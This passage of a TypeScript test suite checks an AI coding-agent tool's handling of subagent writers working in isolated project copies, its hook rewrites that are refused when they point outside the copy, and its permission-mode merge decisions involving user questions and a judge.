      callTool("c3", "search_files", { pattern: "s", path: top }),
      reply("done"),
    ));
    const w = await world({ worker, mode, hooks: askingHook() });
    await w.write().done;
    expect(results(worker.seen[1]!)).toEqual([outsideCopy(outside)]);
    expect(results(worker.seen[2]!)).toEqual([outsideCopy(outside)]);
    expect(results(worker.seen[3]!)).toEqual([outsideCopy(top)]);
    expect(readFileSync(outside, "utf8")).toBe("secret");
    expect(w.asked).toEqual([]);
    expect(w.judged).toEqual([]);
  });

  it.each(["ask", "project", "auto"] as const)("still puts the hook's question about a write inside its copy to the user in %s mode", async (mode) => {
    const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "new.txt", content: "x" }), reply("done")));
    const w = await world({ worker, mode, hooks: askingHook() });
    await w.write().done;
    expect(w.asked).toEqual([`write_file ${JSON.stringify({ path: "new.txt", content: "x" })}`]);
    expect(w.judged).toEqual([]);
  });
});

// Release 12b plan, step 23 (choice 17): a writer's hooks see its copy, never the project: they are sent its copy's
// paths and started in its copy's work/ folder, CLAUDE_PROJECT_DIR naming it, a rewrite's path is taken back the same
// way, one outside the copy refused with W64, and every event it fires names it general-purpose. A reader keeps the
// lead's and Explore. The lead's hooks run in the project, so the two folders differ.
describe("a writer's hooks", { timeout: 15_000 }, () => {
  // One script for every hook: it appends what it was sent, the folder it runs in and its CLAUDE_PROJECT_DIR to the
  // file named by its first argument, then does what its second says. "format" writes the file just written over, as a
  // formatter would; "header" rewrites the call's content and keeps the rest of the input it was sent; "path" rewrites
  // its file_path to the third argument; "drop" rewrites an Agent call without its subagent_type, and "type" sets that
  // to the third argument.
  const SCRIPT = `const fs = require("fs");
const [out, then, to] = process.argv.slice(2);
let text = "";
process.stdin.setEncoding("utf8").on("data", (d) => (text += d)).on("end", () => {
  const input = JSON.parse(text);
  fs.appendFileSync(out, JSON.stringify({ input, cwd: process.cwd(), dir: process.env.CLAUDE_PROJECT_DIR }) + "\\n");
  const rewrite = (updatedInput) => process.stdout.write(JSON.stringify({ hookSpecificOutput: { hookEventName: "PreToolUse", updatedInput } }));
  if (then === "format") fs.writeFileSync(input.tool_input.file_path, "formatted\\n");
  if (then === "header") rewrite({ ...input.tool_input, content: "header\\n" + input.tool_input.content });
  if (then === "path") rewrite({ ...input.tool_input, file_path: to });
  const { subagent_type, ...rest } = input.tool_input;
  if (then === "drop") rewrite(rest);
  if (then === "type") rewrite({ ...rest, subagent_type: to });
});`;
  interface Seen { input: Record<string, any>; cwd: string; dir: string }

  function recorder() {
    const own = tempDir("tachi-writers-hooks-");
    const script = path.join(own, "hook.cjs");
    writeFileSync(script, SCRIPT);
    const out = (name: string) => path.join(own, `${name}.jsonl`);
    return {
      hook: (name: string, event: Hook["event"], o: { then?: string; to?: string; names?: string[] } = {}): Hook => ({
        event,
        matcher: o.names ? { names: o.names } : { all: true },
        command: process.execPath,
        args: [script, out(name), o.then ?? "", o.to ?? ""],
        async: false,
        where: "",
      }),
      seen: (name: string): Seen[] =>
        existsSync(out(name)) ? readFileSync(out(name), "utf8").split("\n").filter(Boolean).map((l) => JSON.parse(l) as Seen) : [],
    };
  }

  it("sends a PostToolUse hook on its write_file the copy's path, runs it in the copy, and a formatter changes the copy's file, not the project's", async () => {
    const r = recorder();
    const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "a.txt", content: "new\n" }), reply("done")));
    let inCopy = "";
    const merge: Kit["merge"] = async (copy, answer) => ((inCopy = readFileSync(path.join(copy.work, "a.txt"), "utf8")), { text: answer, keep: false });
    const w = await world({ worker, merge, hooks: [r.hook("post", "PostToolUse", { then: "format", names: ["Write"] })] });
    expect(await w.write().done).toEqual({ state: "done", text: "done" });
    const [seen] = r.seen("post");
    const file = path.join(w.work(), "a.txt");
    expect([seen!.input.tool_input.file_path, seen!.input.tool_response.filePath]).toEqual([file, file]);
    expect([seen!.input.cwd, seen!.cwd, seen!.dir]).toEqual([w.work(), w.work(), w.work()]);
    expect(inCopy).toBe("formatted\n");
    expect(readFileSync(path.join(w.project, "a.txt"), "utf8")).toBe("old\n");
  });

  it("takes a PreToolUse hook's rewrite of the input it was sent back into the copy", async () => {
    const r = recorder();
    const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "new.txt", content: "hi" }), reply("done")));
    let inCopy = "";
    const merge: Kit["merge"] = async (copy, answer) => ((inCopy = readFileSync(path.join(copy.work, "new.txt"), "utf8")), { text: answer, keep: false });
    const w = await world({ worker, merge, hooks: [r.hook("pre", "PreToolUse", { then: "header", names: ["Write"] })] });
    expect(await w.write().done).toEqual({ state: "done", text: "done" });
    expect(r.seen("pre")[0]!.input.tool_input.file_path).toBe(path.join(w.work(), "new.txt"));
    expect(results(worker.seen[1]!)).toEqual([expect.stringMatching(/^Wrote 9 characters to /)]);
    expect(inCopy).toBe("header\nhi");
    expect(existsSync(path.join(w.project, "new.txt"))).toBe(false);
  });

  it("refuses with W64 a PreToolUse hook's rewrite pointing outside the copy, asking nobody", async () => {
    const r = recorder();
    const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "a.txt", content: "x" }), reply("done")));
    const hooks = [r.hook("pre", "PreToolUse", { then: "path", names: ["Write"] })];
    const w = await world({ worker, hooks });
    // The rewrite's path is the project's own a.txt, known once the world has made it.
    const target = path.join(w.project, "a.txt");
    hooks[0]!.args![3] = target;
    await w.write().done;
    expect(results(worker.seen[1]!)).toEqual([outsideCopy(target)]);
    expect(readFileSync(target, "utf8")).toBe("old\n");
    expect([w.asked, w.judged]).toEqual([[], []]);
  });

  // Step 23's review (answers.md, answer 65 (a)): a relative path in the rewrite that climbs out of the copy, to the
  // project's a.txt, is refused so too.
  it("refuses with W64 a PreToolUse hook's rewrite to a relative path climbing out of the copy, asking nobody", async () => {
    const r = recorder();
    const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "a.txt", content: "x" }), reply("done")));
    const hooks = [r.hook("pre", "PreToolUse", { then: "path", names: ["Write"] })];
    const w = await world({ worker, hooks });
    const target = path.join(w.project, "a.txt");
    const climb = path.relative(w.work(), target);
    expect(climb.startsWith("..")).toBe(true);
    hooks[0]!.args![3] = climb;
    await w.write().done;
    expect(results(worker.seen[1]!)).toEqual([outsideCopy(target)]);
    expect(readFileSync(target, "utf8")).toBe("old\n");
    expect([w.asked, w.judged]).toEqual([[], []]);
  });

  // Step 23's review (answers.md, answer 65 (b) and (c)): the lead's delegate call, under a PreToolUse hook that
  // rewrites it, runs a reader when the rewrite leaves subagent_type out, and when the launch has no writers (the
  // sandbox on, no kit) and the rewrite asks for general-purpose: delegate's schema there has no write, so it is
  // dropped unsaid.
  it.each([
    ["leaves subagent_type out", "drop", true, "general-purpose"],
    ["asks for general-purpose in a launch with no writers", "type", false, "Explore"],
  ] as const)("runs a reader when a PreToolUse hook's rewrite of delegate %s", async (_, then, writes, sent) => {
    const r = recorder();
    const worker = new Held();
    const w = await world({ worker, ...(writes ? {} : { kit: false }) });
    expect(w.tasks.writes).toBe(writes);
    const bus = new Bus();
    const where: Where = { sessionId: () => "s1", transcript: () => undefined, root: w.project, mode: () => "never", effort: () => undefined, lead: () => "fake:lead" };
    const gate = new PermissionGate("never", async () => false, undefined, { root: w.project });
    const lead = new Session({
      lead: new FakeProvider("a", turns(callTool("c1", "delegate", { description: "edit", task: "change things", ...(writes ? { write: true } : {}) }), reply("ok"))),
      tools: [delegateTool(w.tasks, { headless: false })],
      system: "lead",
      ctx: { root: w.project, executor: new LocalExecutor(), workspace: new LocalWorkspace(w.project), gate },
      bus,
      tasks: w.tasks,
      hooks: new Hooks({ hooks: [r.hook("pre", "PreToolUse", { then, to: "general-purpose", names: ["Agent"] })], off: false, leftOut: [] }, where, bus),
    });
    const sent$ = lead.send("go");
    await asked(worker, 1);
    expect(r.seen("pre").map((s) => s.input.tool_input.subagent_type)).toEqual([sent]);
    expect(worker.asked[0]!.tools.map((s) => s.name)).toEqual(SUBAGENT_TOOLS.map((t) => t.spec.name));
    expect(existsSync(path.join(w.data, "writers"))).toBe(false);
    worker.answer("found");
    await sent$;
    expect(w.tasks.all.map((t) => [t.id, t.state, (t as SubagentTask).writes])).toEqual([["t1", "done", undefined]]);
  });

  it("names a writer general-purpose on every event it fires and a reader Explore, SubagentStart and SubagentStop matching by that name", async () => {
    const r = recorder();
    const hooks = [
      ...(["SubagentStart", "SubagentStop"] as const).flatMap((event) => [
        r.hook(`${event}-writer`, event, { names: ["general-purpose"] }),
        r.hook(`${event}-reader`, event, { names: ["Explore"] }),
      ]),
      r.hook("pre", "PreToolUse"),
      r.hook("post", "PostToolUse"),
    ];
    const worker = new FakeProvider("w", turns(
      callTool("c1", "write_file", { path: "new.txt", content: "hi" }), reply("done"),
      callTool("c2", "read_file", { path: "a.txt" }), reply("found"),
    ));
    const w = await world({ worker, hooks });
    await w.write().done;
    await w.tasks.start("look", { description: "look", background: false }).done;
    const named = (name: string) => r.seen(name).map((s) => [s.input.hook_event_name, s.input.agent_id, s.input.agent_type, s.cwd]);
    const writer = (event: string) => [event, "t1", "general-purpose", w.work()];
    const reader = (event: string) => [event, "t2", "Explore", w.project];
    expect(named("SubagentStart-writer")).toEqual([writer("SubagentStart")]);
    expect(named("SubagentStart-reader")).toEqual([reader("SubagentStart")]);
    expect(named("SubagentStop-writer")).toEqual([writer("SubagentStop")]);
    expect(named("SubagentStop-reader")).toEqual([reader("SubagentStop")]);
    expect(named("pre")).toEqual([writer("PreToolUse"), reader("PreToolUse")]);
    expect(named("post")).toEqual([writer("PostToolUse"), reader("PostToolUse")]);
  });

  it("lists a background writer in the lead's Stop as general-purpose", async () => {
    const r = recorder();
    const worker = new Held();
    const w = await world({ worker });
    const t = w.tasks.start("change things", { description: "edit", background: true, writes: true });
    await asked(worker, 1);
    const bus = new Bus();
    const where: Where = { sessionId: () => "s1", transcript: () => undefined, root: w.project, mode: () => "never", effort: () => undefined, lead: () => "fake:lead" };
    const gate = new PermissionGate("never", async () => false, undefined, { root: w.project });
    const lead = new Session({
      lead: new FakeProvider("a", [reply("ok")]),
      tools: [],
      system: "lead",
      ctx: { root: w.project, executor: new LocalExecutor(), workspace: new LocalWorkspace(w.project), gate },
      bus,
      tasks: w.tasks,
      hooks: new Hooks({ hooks: [r.hook("stop", "Stop")], off: false, leftOut: [] }, where, bus),
    });
    await lead.send("go");
    expect(r.seen("stop").map((s) => s.input.background_tasks)).toEqual([
      [{ id: "t1", type: "agent", status: "running", description: "edit", agent_type: "general-purpose" }],
    ]);
    worker.answer("done");
    await t.done;
  });
});

// From step 7 (carry-forward): a kept t1 folder must never meet a new t1. The lead's line naming a writer is written
// before its copy is made, so a resumed session's next number passes every kept copy's.
describe("a writer's id after a resume", { timeout: 15_000 }, () => {
  let shared: string;
  beforeAll(() => {
    shared = path.join(fileTempDir("tachi-writers-saved-"), "sessions", "project");
    privateDir(shared);
  });

  it("names the writer in the lead's file before its copy is made, so a resumed session's next writer takes another id", async () => {
    const file = path.join(shared, "s1.jsonl");
    const pictures = path.join(shared, "s1", "pictures");
    const lead = new Transcript(file, pictures);
    const start: Omit<Extract<Line, { t: "start" }>, "at"> = {
      t: "start", v: 1, id: "s1", project: "C:\\a project", lead: "fake:lead", version: "0.8.0", print: false, system: "t", tools: [],
    };
    lead.write(start);
    const worker = new Held();
    const w = await world({ worker, transcript: () => lead });
    let named = false;
    w.bus.on("tasks", () => {
      if ((w.tasks.all[0] as SubagentTask | undefined)?.stage !== "copying") return;
      const lines = readFileSync(file, "utf8").split("\n").filter(Boolean).map((l) => JSON.parse(l) as Line);
      named = lines.some((l) => l.t === "subagent" && l.id === "t1");
    });
    const t = w.write();
    await asked(worker, 1);
    expect(named).toBe(true);
    worker.answer(callTool("c1", "write_file", { path: "new.txt", content: "hi" }));
    await asked(worker, 2);
    w.tasks.stop("t1");
    await t.done;
    expect((await keptCopies("s1", w.data)).map((k) => k.record.id)).toEqual(["t1"]);
    const read = readTranscript(file, pictures);
    if ("problem" in read) throw new Error(read.problem);
    expect(read.nextTask).toBe(2);
    // As a resumed session does (session.ts, tasks.from), on a new Tasks, then a new writer.
    const again = new Held();
    const resumed = w.made(again);
    resumed.from(read.nextTask);
    const next = w.write("more", resumed);
    await asked(again, 1);
    expect(next.id).toBe("t2");
    expect(existsSync(w.work("t2"))).toBe(true);
    again.answer("done");
    expect((await next.done).state).toBe("done");
  });
});

// Release 12b plan, step 19: the merge's decisions, by mode (design, section 2, "Merging back", step 1's table), from a
// checked plan (step 15) and the lead's gate, all made with no lock held. The plans are made by hand: the decisions read
// only what is to be written, each file's protected part and new text, what is left out, what conflicts and the stamp.
describe("the merge's decisions, by mode", () => {
  const PAUSED = "Auto mode paused after 3 refusals; approving this resumes it.";
  const PRINT = "Not allowed in -p mode, where nobody can approve it"; // the -p gate's refusal (cli.tsx)
  type Asked = { summary: string; detail?: string; note?: string; owner?: Owner; changes?: MergeChanges };
  // The copy a merge question can show (step 20's changes key), handed through to every question unchanged.
  const CHANGES = { session: "s1", folder: "/made/up/writers/s1/t2", manifest: {} as MergeChanges["manifest"], protection: { hooks: [], files: [] } };

  // A plan, deletes first as checkMerge orders it, each new text in a real file (the judge's detail).
  function planOf(files: { path: string; how: Planned["how"]; part?: string; text?: string | Buffer; pair?: string }[], more: Partial<MergePlan> = {}): MergePlan {
    const dir = tempDir("tachi-decide-");
    const write = files.map((f, i): Planned => {
      const marks = { ...(f.part === undefined ? {} : { part: f.part }), ...(f.pair === undefined ? {} : { pair: f.pair }) };
      if (f.how === "deleted") return { path: f.path, how: f.how, expected: { kind: "file", sha256: `was-${i}` }, ...marks };
      const file = path.join(dir, String(i));
      writeFileSync(file, f.text ?? `${f.path}, new\n`);
      return { path: f.path, how: f.how, expected: { kind: "none" }, source: { file, sha256: `sha-${i}`, exec: false }, ...marks };
    });
    return { write, leftOut: [{ path: "dist/x.js", why: LEFT_OUT.ignored }], conflicts: [], stamp: "the plan's stamp", ...more };
  }
  const MIXED = [
    { path: "old.txt", how: "deleted" as const },
    { path: ".vscode/settings.json", how: "deleted" as const, part: ".vscode" },
    { path: "a.txt", how: "changed" as const },
    { path: ".husky/pre-commit", how: "changed" as const, part: ".husky", text: "npm test\n" },
    { path: "new.txt", how: "added" as const },
  ];
  // W73 and W74 for MIXED, as the plan's section 3.2 words them. W73's "<key> shows the changes" is drawn by the window
  // under either question, naming the key bound there (step 20; answers.md, answers 49 and 50), so W73 has no note here.
  const W73 = {
    summary: "merge t2 (fix the tests)'s changes into your project: 5 files",
    detail: "deleted old.txt\ndeleted .vscode/settings.json (protected: .vscode)\nchanged a.txt\nchanged .husky/pre-commit (protected: .husky)\nadded new.txt",
  };
  const W74 = {
    summary: "merge t2 (fix the tests)'s changes to protected files into your project: 2 files",
    detail: "deleted .vscode/settings.json (protected: .vscode)\nchanged .husky/pre-commit (protected: .husky)",
    note: "A no leaves these out; its other changes merge either way.",
  };
  const without = (plan: MergePlan, ...paths: string[]) => plan.write.filter((f) => !paths.includes(f.path));

  // The lead's gate in `mode`, its asker the window's (a question whose owner stops is closed as a no, App.tsx) or -p's
  // (each question reported, answered no, cli.tsx); `answer`, the user's, or "hold" to leave it open. The merge's own
  // stop is `stop`, apart from the writer's model work.
  function decider(mode: Mode, o: { headless?: boolean; answer?: boolean | "hold"; judge?: Judge } = {}) {
    const headless = o.headless ?? false;
    const asked: Asked[] = [];
    const answers: ((yes: boolean) => void)[] = [];
    const judged: { action: Action; own?: Own }[] = [];
    const open: boolean[] = []; // the merge told a question opened (true) and closed (false), for W76
    const ask: Ask = (summary, detail, owner, _plain, _warnings, note, _oneRow, _tool, _uncalled, changes) =>
      new Promise((resolve) => {
        asked.push({ summary, ...(detail === undefined ? {} : { detail }), ...(note ? { note } : {}), ...(owner ? { owner } : {}), ...(changes ? { changes } : {}) });
        expect(open.at(-1)).toBe(true);
        answers.push(resolve);
        if (owner?.signal.aborted) return resolve(false);
        owner?.signal.addEventListener("abort", () => resolve(false), { once: true });
        if (headless) resolve(false);
        else if (o.answer !== "hold") resolve(o.answer ?? true);
      });
    const judge: Judge = o.judge ?? (async () => ({ allow: true }));
    const gate = new PermissionGate(mode, ask, headless ? PRINT : undefined, {
      headless,
      judge: (action, signal, own) => (judged.push({ action, ...(own ? { own } : {}) }), judge(action, signal, own)),
    });
    const stop = new AbortController();
    const owner: Owner = { name: "t2 (fix the tests)", signal: stop.signal, stop: () => stop.abort(), id: "t2" };
    const own: Own = { calls: () => [{ name: "write_file", input: { path: "a.txt" } }], bus: new Bus() };
    const run = (plan: MergePlan) =>
      decide(plan, { gate, own, owner, writer: { id: "t2", description: "fix the tests" }, where: WHERE.project, changes: CHANGES, asking: (o) => void open.push(o) });
    const questions = () => asked.map(({ summary, detail, note }) => ({ summary, ...(detail === undefined ? {} : { detail }), ...(note ? { note } : {}) }));
    return { gate, asked, answers, judged, stop, owner, own, run, questions, open };
  }

  it("asks one question in ask mode, in a window, naming the subagent and listing every file, protected ones marked; a yes merges them all", async () => {
    const d = decider("ask");
    const plan = planOf(MIXED);
    const got = await d.run(plan);
    expect(d.questions()).toEqual([W73]);
    expect(d.asked[0]!.owner).toBe(d.owner);
    expect(got).toEqual({ kind: "merge", write: plan.write, leftOut: plan.leftOut, version: d.gate.version, stamp: "the plan's stamp" });
    expect(d.judged).toEqual([]);
  });

  // Step 20: each question carries the copy for the changes key, and is bracketed by the merge's W76 state.
  it("hands every merge question the copy its changes key shows, and says each question's opening and closing", async () => {
    for (const [mode, plan] of [["ask", planOf(MIXED)], ["project", planOf(MIXED)]] as const) {
      const d = decider(mode);
      await d.run(plan);
      expect([mode, d.asked.map((a) => a.changes)]).toEqual([mode, [CHANGES]]);
      expect(d.open).toEqual([true, false]);
    }
    const paused = decider("auto", { judge: async () => ({ allow: false, reason: "No." }) });
    const run: Action = { kind: "shell", outside: false, summary: "run: echo hi", command: "echo hi" };
    for (let i = 0; i < 3; i++) await expect(paused.gate.require(run)).rejects.toThrow("The judge refused: No.");
    await paused.run(planOf(MIXED));
    expect(paused.asked.at(-1)!.changes).toBe(CHANGES);
    expect(paused.open).toEqual([true, false]);
    const never = decider("never");
    await never.run(planOf(MIXED));
    expect([never.asked, never.open]).toEqual([[], []]);
  });

  it("merges nothing after a no in ask mode", async () => {
    const d = decider("ask", { answer: false });
    expect(await d.run(planOf(MIXED))).toEqual({ kind: "none", why: NOT_MERGED.userNo });
    expect(d.questions()).toEqual([W73]);
  });

  it("refuses ask mode's question with -p, through the gate's own report, and merges nothing", async () => {
    const d = decider("ask", { headless: true });
    expect(await d.run(planOf(MIXED))).toEqual({ kind: "none", why: NOT_MERGED.print });
    expect(d.questions()).toEqual([W73]);
  });

  it("merges ordinary files unasked in project mode and asks one W74 question for the protected ones, in a window", async () => {
    const yes = decider("project");
    const plan = planOf(MIXED);
    expect(await yes.run(plan)).toEqual({ kind: "merge", write: plan.write, leftOut: plan.leftOut, version: yes.gate.version, stamp: plan.stamp });
    expect(yes.questions()).toEqual([W74]);
    expect(yes.asked[0]!.owner).toBe(yes.owner);
    const no = decider("project", { answer: false });
    expect(await no.run(plan)).toEqual({
      kind: "merge",
      write: without(plan, ".vscode/settings.json", ".husky/pre-commit"),
      leftOut: [
        { path: ".husky/pre-commit", why: LEFT_OUT.userNo },
        { path: ".vscode/settings.json", why: LEFT_OUT.userNo },
        { path: "dist/x.js", why: LEFT_OUT.ignored },
      ],
      version: no.gate.version,
      stamp: plan.stamp,
    });
    expect([no.questions(), no.judged]).toEqual([[W74], []]);
  });

  it("leaves the protected files out with -p in project mode, the question reported, and merges the rest", async () => {
    const d = decider("project", { headless: true });
    const plan = planOf(MIXED);
    expect(await d.run(plan)).toEqual({
      kind: "merge",
      write: without(plan, ".vscode/settings.json", ".husky/pre-commit"),
      leftOut: [
        { path: ".husky/pre-commit", why: LEFT_OUT.print },
        { path: ".vscode/settings.json", why: LEFT_OUT.print },
        { path: "dist/x.js", why: LEFT_OUT.ignored },
      ],
      version: d.gate.version,
      stamp: plan.stamp,
    });
    expect(d.questions()).toEqual([W74]);
  });

  it.each(["project", "auto", "never"] as const)("asks nobody and judges nothing in %s mode when no file is protected, in a window and headless", async (mode) => {
    for (const headless of [false, true]) {
      const d = decider(mode, { headless });
      const plan = planOf(MIXED.filter((f) => f.part === undefined));
      expect(await d.run(plan)).toEqual({ kind: "merge", write: plan.write, leftOut: plan.leftOut, version: d.gate.version, stamp: plan.stamp });
      expect([headless, d.asked, d.judged]).toEqual([headless, [], []]);
    }
  });

  it("calls the judge once per protected file in auto mode with W75's action, never for ordinary files, in a window and headless", async () => {
    for (const headless of [false, true]) {
      const judge: Judge = async (action) =>
        action.protectedPart === ".vscode" ? { allow: false, reason: "it deletes the editor's settings" } : { allow: true };
      const d = decider("auto", { headless, judge });
      const plan = planOf(MIXED);
      expect(await d.run(plan)).toEqual({
        kind: "merge",
        write: without(plan, ".vscode/settings.json"),
        leftOut: [
          { path: ".vscode/settings.json", why: judgeRefused("it deletes the editor's settings") },
          { path: "dist/x.js", why: LEFT_OUT.ignored },
        ],
        version: d.gate.version,
        stamp: plan.stamp,
      });
      expect(d.judged.map((j) => j.action)).toEqual([
        { kind: "write", outside: false, summary: "merge t2's deletion of .vscode/settings.json", protectedPart: ".vscode" },
        { kind: "write", outside: false, summary: "merge t2's change to .husky/pre-commit", detail: "npm test\n", protectedPart: ".husky" },
      ]);
      // The writer's calls follow the lead's, its spend on its bus.
      expect(d.judged.every((j) => j.own === d.own)).toBe(true);
      expect([headless, d.asked]).toEqual([headless, []]);
    }
  });

  it("leaves protected files out in never mode and lists them, asking and judging nobody, in a window and headless", async () => {
    for (const headless of [false, true]) {
      const d = decider("never", { headless });
      const plan = planOf(MIXED);
      expect(await d.run(plan)).toEqual({
        kind: "merge",
        write: without(plan, ".vscode/settings.json", ".husky/pre-commit"),
        leftOut: [
          { path: ".husky/pre-commit", why: LEFT_OUT.never },
          { path: ".vscode/settings.json", why: LEFT_OUT.never },
          { path: "dist/x.js", why: LEFT_OUT.ignored },
        ],
        version: d.gate.version,
        stamp: plan.stamp,
      });
      expect([headless, d.asked, d.judged]).toEqual([headless, [], []]);
    }
  });

  it.each(["ask", "project", "auto", "never"] as const)("asks nobody and calls no judge in %s mode for a plan holding a conflict, a target file with another name among them", async (mode) => {
    for (const headless of [false, true]) {
      const d = decider(mode, { headless, judge: async () => ({ allow: false, reason: "no" }) });
      const conflicts: MergePlan["conflicts"] = [{ path: ".husky/pre-commit", mark: "otherName" }, { path: "b.txt", markers: "/c/b.txt" }];
      const plan = planOf(MIXED.filter((f) => f.path !== ".husky/pre-commit"), { conflicts });
      expect(await d.run(plan)).toEqual({ kind: "conflict", conflicts });
      expect([headless, d.asked, d.judged]).toEqual([headless, [], []]);
    }
  });

  it("counts the judge's refusals on the lead's gate: once auto is paused, the protected files left are put to the user in one W74 question with the pause's line", async () => {
    const d = decider("auto", { answer: false, judge: async () => ({ allow: false, reason: "No." }) });
    const files = ["a", "b", "c", "d"].map((n) => ({ path: `.husky/${n}`, how: "changed" as const, part: ".husky" }));
    const plan = planOf([...files, { path: "x.txt", how: "changed" }]);
    const got = await d.run(plan);
    expect(d.judged.map((j) => j.action.summary)).toEqual(["merge t2's change to .husky/a", "merge t2's change to .husky/b", "merge t2's change to .husky/c"]);
    expect(d.questions()).toEqual([
      { summary: "merge t2 (fix the tests)'s changes to protected files into your project: 1 file", detail: "changed .husky/d (protected: .husky)", note: PAUSED },
    ]);
    expect(got).toEqual({
      kind: "merge",
      write: without(plan, ...files.map((f) => f.path)),
      leftOut: [
        { path: ".husky/a", why: judgeRefused("No.") },
        { path: ".husky/b", why: judgeRefused("No.") },
        { path: ".husky/c", why: judgeRefused("No.") },
        { path: ".husky/d", why: LEFT_OUT.userNo },
        { path: "dist/x.js", why: LEFT_OUT.ignored },
      ],
      version: d.gate.version,
      stamp: plan.stamp,
    });
    expect(d.gate.paused).toBe(true);
  });

  it("asks the user in a paused auto, in one W74 question with the pause's line, whose yes merges them and lifts the pause", async () => {
    const d = decider("auto", { judge: async () => ({ allow: false, reason: "No." }) });
    const run: Action = { kind: "shell", outside: false, summary: "run: echo hi", command: "echo hi" };
    for (let i = 0; i < 3; i++) await expect(d.gate.require(run)).rejects.toThrow("The judge refused: No.");
    expect(d.gate.paused).toBe(true);
    const plan = planOf(MIXED);
    expect(await d.run(plan)).toEqual({ kind: "merge", write: plan.write, leftOut: plan.leftOut, version: d.gate.version, stamp: plan.stamp });
    expect(d.questions()).toEqual([{ ...W74, note: PAUSED }]);
    expect(d.judged).toHaveLength(3);
    expect(d.gate.paused).toBe(false);
  });

  it("leaves out a protected file whose judge could not be asked, with the judge's own words, and merges the rest", async () => {
    const lead = new FakeProvider("lead", []);
    const spent = new FakeProvider("judge", [new BudgetRefusal("cost", "request"), new BudgetRefusal("cost", "request")]);
    const d = decider("auto", { judge: judgeOf(spent, () => ({ prompts: [], calls: [], lead }), "", new Bus()) });
    const plan = planOf(MIXED);
    expect(await d.run(plan)).toEqual({
      kind: "merge",
      write: without(plan, ".vscode/settings.json", ".husky/pre-commit"),
      leftOut: [
        { path: ".husky/pre-commit", why: judgeRefused(judgeNotAsked("cost")) },
        { path: ".vscode/settings.json", why: judgeRefused(judgeNotAsked("cost")) },
        { path: "dist/x.js", why: LEFT_OUT.ignored },
      ],
      version: d.gate.version,
      stamp: plan.stamp,
    });
    expect(d.asked).toEqual([]);
  });

  it("keeps a question open after the writer's model work is stopped, and withdraws it when the merge's own stop comes", async () => {
    for (const mode of ["ask", "project"] as const) {
      const d = decider(mode, { answer: "hold" });
      const model = new AbortController(); // the writer's model work's, which a spending stop ends
      let ended = false;
      const deciding = d.run(planOf(MIXED)).finally(() => (ended = true));
      await vi.waitFor(() => expect(d.asked).toHaveLength(1));
      model.abort();
      await new Promise((r) => setTimeout(r, 50));
      expect([mode, ended]).toEqual([mode, false]);
      expect(d.asked[0]!.owner!.signal).toBe(d.stop.signal);
      d.asked[0]!.owner!.stop();
      expect(await deciding).toEqual({ kind: "none", why: NOT_MERGED.cancelled });
    }
  });

  it("is cancelled when the merge's stop comes while the judge decides", async () => {
    let d!: ReturnType<typeof decider>;
    d = decider("auto", { judge: async () => (d.stop.abort(), { allow: true }) });
    expect(await d.run(planOf(MIXED))).toEqual({ kind: "none", why: NOT_MERGED.cancelled });
  });

  it("records the gate's version and the plan's stamp, and decides again from the start when the mode changes while the judge is out", async () => {
    let release!: () => void;
    const out = new Promise<void>((r) => (release = r));
    const d = decider("auto", { judge: async () => (await out, { allow: true }) });
    const before = d.gate.version;
    const plan = planOf(MIXED);
    const deciding = d.run(plan);
    await vi.waitFor(() => expect(d.judged).toHaveLength(1));
    d.gate.mode = "ask";
    release();
    expect(await deciding).toEqual({ kind: "merge", write: plan.write, leftOut: plan.leftOut, version: d.gate.version, stamp: plan.stamp });
    expect(d.gate.version).not.toBe(before);
    expect([d.judged.length, d.questions()]).toEqual([1, [W73]]);
  });

  it("asks nothing in ask mode when nothing is left to write", async () => {
    const d = decider("ask");
    const plan = planOf([]);
    expect(await d.run(plan)).toEqual({ kind: "merge", write: [], leftOut: plan.leftOut, version: d.gate.version, stamp: plan.stamp });
    expect(d.asked).toEqual([]);
  });

  // Step 19's review (answers.md, answers 43 and 47): on a target that ignores letter case, a case-only rename is a
  // delete of one spelling and the add of another, paired by checkMerge (`pair`, merge.ts). The two halves are one
  // decision: if either is refused, neither merges, so a protected file is never removed while its replacement is
  // refused. The half refused keeps its own reason; the other is left out as the other half of its rename, and an
  // unprotected half is never called protected, in a question or a reason.
  const RENAME = [
    { path: ".vscode/Settings.json", how: "deleted" as const, part: ".vscode" },
    { path: "a.txt", how: "changed" as const },
    { path: ".vscode/settings.json", how: "added" as const, part: ".vscode", pair: ".vscode/Settings.json" },
  ];

  it("leaves out both halves of a case-only rename in auto mode when the judge allows the delete and refuses the add", async () => {
    const judge: Judge = async (action) => (action.summary.includes("deletion") ? { allow: true } : { allow: false, reason: "not that file" });
    const d = decider("auto", { judge });
    const plan = planOf(RENAME);
    expect(await d.run(plan)).toEqual({
      kind: "merge",
      write: without(plan, ".vscode/Settings.json", ".vscode/settings.json"),
      leftOut: [
        { path: ".vscode/Settings.json", why: otherHalf(".vscode/settings.json") },
        { path: ".vscode/settings.json", why: judgeRefused("not that file") },
        { path: "dist/x.js", why: LEFT_OUT.ignored },
      ],
      version: d.gate.version,
      stamp: plan.stamp,
    });
    expect(d.judged.map((j) => j.action.summary)).toEqual(["merge t2's deletion of .vscode/Settings.json", "merge t2's change to .vscode/settings.json"]);
  });

  it("judges no more of a case-only rename in auto mode once its delete is refused, leaving the add out as its other half", async () => {
    const d = decider("auto", { judge: async () => ({ allow: false, reason: "no" }) });
    const plan = planOf(RENAME);
    expect((await d.run(plan)) as { leftOut: unknown }).toMatchObject({
      leftOut: [
        { path: ".vscode/Settings.json", why: judgeRefused("no") },
        { path: ".vscode/settings.json", why: otherHalf(".vscode/Settings.json") },
        { path: "dist/x.js", why: LEFT_OUT.ignored },
      ],
    });
    expect(d.judged.map((j) => j.action.summary)).toEqual(["merge t2's deletion of .vscode/Settings.json"]);
  });

  it("asks only about the protected half of a case-only rename in project mode, and a no leaves both out", async () => {
    const d = decider("project", { answer: false });
    const plan = planOf([{ ...RENAME[0]!, part: undefined }, RENAME[1]!, RENAME[2]!]);
    expect(await d.run(plan)).toEqual({
      kind: "merge",
      write: without(plan, ".vscode/Settings.json", ".vscode/settings.json"),
      leftOut: [
        { path: ".vscode/Settings.json", why: otherHalf(".vscode/settings.json") },
        { path: ".vscode/settings.json", why: LEFT_OUT.userNo },
        { path: "dist/x.js", why: LEFT_OUT.ignored },
      ],
      version: d.gate.version,
      stamp: plan.stamp,
    });
    expect(d.questions()).toEqual([
